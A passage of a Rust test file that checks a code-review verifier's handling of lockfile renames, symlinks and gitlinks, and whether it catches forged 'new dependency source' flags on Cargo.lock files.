    repo.symlink("deep/a", "../target.txt");
    let head = repo.commit("move");
    let s = Scenario { repo, base, head };
    let mut m = build(&s);
    check(&s, &m).expect("the honest model passes");
    assert_eq!(
        hunk_of(&mut m, "notes/old.md").content_kind,
        review_core::ContentKind::Governance
    );
    // The new path alone would say prose.
    hunk_of(&mut m, "notes/old.md").content_kind = review_core::ContentKind::Prose;
    assert_eq!(code_of(check(&s, &m)), "content_kind_mismatch");
    let mut m = build(&s);
    assert_eq!(
        hunk_of(&mut m, "deep/a").change_kind,
        review_core::ChangeKind::Edit
    );
    hunk_of(&mut m, "deep/a").change_kind = review_core::ChangeKind::Renamed;
    assert_eq!(code_of(check(&s, &m)), "change_kind_mismatch");
}

// ---- the baseline of lockfile_new_source (R50) ----

/// The verifier uses the same baseline: the exact renames (read from the blob in
/// the zero-line branch) and the pair shared by two paths with different old
/// names (the cache must not answer one for the other), in either path order.
#[test]
fn the_verifier_agrees_on_the_baseline_of_a_lockfile_rename() {
    let s = review_testkit::lockfile_baseline();
    let m = build(&s);
    check(&s, &m).expect("the honest model passes");
    for path in [
        "exact_in/Cargo.lock",
        "junk/Cargo.lock",
        "w/Cargo.lock",
        "b/Cargo.lock",
        "Cargo.lock",
        "y/Cargo.lock",
    ] {
        assert_eq!(
            hunk_of(&mut m.clone(), path).flags,
            [Flag::LockfileNewSource],
            "{path}"
        );
        let mut lie = m.clone();
        hunk_of(&mut lie, path).flags.clear();
        assert_eq!(code_of(check(&s, &lie)), "flags_mismatch", "{path}");
    }
    for path in [
        "vendor/out.dat",
        "fold/CARGO.LOCK",
        "plain/Cargo.lock",
        "m/Cargo.lock",
        "case/Cargo.lock",
    ] {
        let mut lie = m.clone();
        hunk_of(&mut lie, path).flags = vec![Flag::LockfileNewSource];
        assert_eq!(code_of(check(&s, &lie)), "flags_mismatch", "{path}");
    }
}

/// The same shared blob pair with the path order reversed: the in-place
/// modification sorts after the rename.
#[test]
fn a_shared_pair_with_two_old_names_is_checked_for_each_in_either_order() {
    for (modified, renamed) in [
        ("m/Cargo.lock", "w/Cargo.lock"),
        ("z/Cargo.lock", "a/Cargo.lock"),
    ] {
        let old = b"version = 3\n# s\n\n[[package]]\nname = \"p\"\nversion = \"1\"\nsource = \"registry+a\"\n\n[[package]]\nname = \"q\"\nversion = \"1\"\nsource = \"registry+a\"\n\n[[package]]\nname = \"r\"\nversion = \"1\"\nsource = \"registry+a\"\n";
        let new = [old.as_slice(), b"# comment\n"].concat();
        let mut repo = RepoBuilder::new();
        repo.write(modified, old);
        repo.write("v/s.toml", old);
        let base = repo.commit("base");
        repo.write(modified, &new);
        repo.remove("v/s.toml");
        repo.write(renamed, &new);
        let head = repo.commit("head");
        let s = Scenario { repo, base, head };
        let mut m = build(&s);
        assert_eq!(hunk_of(&mut m, modified).flags, [], "{modified}");
        assert_eq!(
            hunk_of(&mut m, renamed).flags,
            [Flag::LockfileNewSource],
            "{renamed}"
        );
        check(&s, &m).unwrap_or_else(|e| panic!("{modified} {renamed}: {e}"));
    }
}

/// An exact rename into the lockfile's name whose blob the tool does not read
/// (over the blob cap, a symlink whose target text happens to be TOML) cannot be
/// proved to hold no source: both flag, and the verifier agrees without reading
/// the blob as text.
#[test]
fn the_verifier_agrees_on_an_unread_exact_rename_into_the_lockfile_name() {
    let mut repo = RepoBuilder::new();
    let body: String = (0..30).map(|i| format!("# padding {i:03}\n")).collect();
    repo.write("vendor/big.toml", format!("version = 3\n{body}").as_bytes());
    repo.symlink("v/link", "k=1");
    let base = repo.commit("base");
    repo.remove("vendor/big.toml");
    repo.write(
        "exact/Cargo.lock",
        format!("version = 3\n{body}").as_bytes(),
    );
    repo.remove("v/link");
    repo.symlink("w/Cargo.lock", "k=1");
    let head = repo.commit("move");
    let s = Scenario { repo, base, head };
    let opts = Options {
        max_blob_bytes: 100,
        ..Options::default()
    };
    let m = build_with(&s, &opts);
    check_with(&s, &m, &opts).expect("the honest model passes");
    for path in ["exact/Cargo.lock", "w/Cargo.lock"] {
        assert_eq!(
            hunk_of(&mut m.clone(), path).flags,
            [Flag::LockfileNewSource],
            "{path}"
        );
        let mut lie = m.clone();
        hunk_of(&mut lie, path).flags.clear();
        assert_eq!(
            code_of(check_with(&s, &lie, &opts)),
            "flags_mismatch",
            "{path}"
        );
    }
}

// ---- review of the lockfile baseline (F1, F4, F5 of the second review) ----

/// A symlink whose target is `#` and a file that holds `#` are one blob. Renamed
/// exactly into `Cargo.lock` names, the symlink is never read (the engine flags
/// it) and the file is read and parsed (`#` is a comment: no source, no flag). The
/// verifier must not let the answer for the symlink answer for the file, in
/// either path order.
#[test]
fn a_symlink_and_a_file_that_share_a_blob_get_their_own_answer_in_either_order() {
    for (link_dir, file_dir) in [("a", "z"), ("z", "a")] {
        let mut repo = RepoBuilder::new();
        repo.symlink("l/x", "#");
        repo.write("f/y", b"#");
        let base = repo.commit("base");
        repo.remove("l/x");
        repo.remove("f/y");
        repo.symlink(format!("{link_dir}/Cargo.lock"), "#");
        repo.write(format!("{file_dir}/Cargo.lock"), b"#");
        let head = repo.commit("head");
        let s = Scenario { repo, base, head };
        let mut m = build(&s);
        assert_eq!(
            hunk_of(&mut m, &format!("{link_dir}/Cargo.lock")).flags,
            [Flag::LockfileNewSource],
            "the symlink is never read"
        );
        assert_eq!(
            hunk_of(&mut m, &format!("{file_dir}/Cargo.lock")).flags,
            [],
            "a comment has no source"
        );
        check(&s, &m).unwrap_or_else(|e| panic!("{link_dir} {file_dir}: {e}"));
    }
}

/// The same with a gitlink whose id is the id of an existing blob.
#[test]
fn a_gitlink_and_a_file_that_share_an_oid_get_their_own_answer_in_either_order() {
    for (link_dir, file_dir) in [("a", "z"), ("z", "a")] {
        let mut repo = RepoBuilder::new();
        repo.write("f/y", b"#");
        repo.write("keep", b"k");
        repo.commit("first");
        let blob = repo.git(&["rev-parse", "HEAD:f/y"]).trim().to_owned();
        repo.git(&[
            "update-index",
            "--add",
            "--cacheinfo",
            &format!("160000,{blob},g/sub"),
        ]);
        repo.git(&["commit", "--quiet", "-m", "gitlink"]);
        let base = repo.git(&["rev-parse", "HEAD"]).trim().to_owned();
        repo.git(&["rm", "--quiet", "--cached", "g/sub"]);
        repo.git(&[
            "update-index",
            "--add",
            "--cacheinfo",
            &format!("160000,{blob},{link_dir}/Cargo.lock"),
        ]);
        std::fs::create_dir_all(repo.path().join(file_dir)).unwrap();
        repo.git(&["mv", "f/y", &format!("{file_dir}/Cargo.lock")]);
        repo.git(&["commit", "--quiet", "-m", "head"]);
        let head = repo.git(&["rev-parse", "HEAD"]).trim().to_owned();
        let s = Scenario { repo, base, head };
        let mut m = build(&s);
        assert_eq!(
            hunk_of(&mut m, &format!("{link_dir}/Cargo.lock")).flags,
            [Flag::LockfileNewSource],
            "a gitlink is never read"
        );
        assert_eq!(
            hunk_of(&mut m, &format!("{file_dir}/Cargo.lock")).flags,
            [],
            "{link_dir} {file_dir}"
        );
        check(&s, &m).unwrap_or_else(|e| panic!("{link_dir} {file_dir}: {e}"));
    }
}

/// A gitlink exactly renamed into the lockfile's name, with an id that no object
/// store holds, is flagged and the model passes `check` (F4: it kills the mutant
/// that drops `Submodule` from the engine's list of unread kinds).
#[test]
fn a_gitlink_with_an_absent_oid_renamed_into_the_lockfile_name_is_flagged() {
    let absent = review_testkit::GITLINK_OID;
    let mut repo = RepoBuilder::new();
    repo.write("keep", b"k");
    repo.commit("first");
    repo.git(&[
        "update-index",
        "--add",
        "--cacheinfo",
        &format!("160000,{absent},g/sub"),
    ]);
    repo.git(&["commit", "--quiet", "-m", "gitlink"]);
    let base = repo.git(&["rev-parse", "HEAD"]).trim().to_owned();
    repo.git(&["rm", "--quiet", "--cached", "g/sub"]);
    repo.git(&[
        "update-index",
        "--add",
        "--cacheinfo",
        &format!("160000,{absent},h/Cargo.lock"),
    ]);
    repo.git(&["commit", "--quiet", "-m", "head"]);
    let head = repo.git(&["rev-parse", "HEAD"]).trim().to_owned();
    let s = Scenario { repo, base, head };
    let mut m = build(&s);
    assert_eq!(
        hunk_of(&mut m, "h/Cargo.lock").flags,
        [Flag::LockfileNewSource]
    );
    check(&s, &m).expect("the honest model passes");
    hunk_of(&mut m, "h/Cargo.lock").flags.clear();
    assert_eq!(code_of(check(&s, &m)), "flags_mismatch");
}

/// F5: a blob pair shared by a rename from another name and an in-place edit, in
/// which the old-blob baseline flags too. The verifier keeps one answer for each
/// baseline; with the rename path sorted first, a cache that used one slot for
/// both would give the later path the answer of the empty baseline (here the same
/// `true`) and the other way round on the next pair.
#[test]
fn a_shared_pair_where_the_old_baseline_flags_is_checked_for_each_in_either_order() {
    for (renamed, modified) in [
        ("a/Cargo.lock", "z/Cargo.lock"),
        ("z/Cargo.lock", "a/Cargo.lock"),
    ] {
        let old = b"version = 3\n# s\n\n[[package]]\nname = \"p\"\nversion = \"1\"\nsource = \"registry+a\"\n\n[[package]]\nname = \"q\"\nversion = \"1\"\nsource = \"registry+a\"\n\n[[package]]\nname = \"r\"\nversion = \"1\"\nsource = \"registry+a\"\n";
        let new = [
            old.as_slice(),
            b"\n[[package]]\nname = \"s\"\nversion = \"1\"\nsource = \"registry+evil\"\n",
        ]
        .concat();
        let mut repo = RepoBuilder::new();
        repo.write(modified, old);
        repo.write("v/s.toml", old);
        let base = repo.commit("base");
        repo.write(modified, &new);
        repo.remove("v/s.toml");
        repo.write(renamed, &new);
        let head = repo.commit("head");
        let s = Scenario { repo, base, head };
        let mut m = build(&s);
        // Both flag, for two different reasons: a new source against the old
        // blob, and a source against the empty baseline.
        assert_eq!(hunk_of(&mut m, modified).flags, [Flag::LockfileNewSource]);
        assert_eq!(hunk_of(&mut m, renamed).flags, [Flag::LockfileNewSource]);
        check(&s, &m).unwrap_or_else(|e| panic!("{renamed} {modified}: {e}"));
        // And a forged absence on either is caught, so neither answer is lost.
        for path in [renamed, modified] {
            let mut lie = m.clone();
            hunk_of(&mut lie, path).flags.clear();
            assert_eq!(code_of(check(&s, &lie)), "flags_mismatch", "{path}");
        }
    }
}
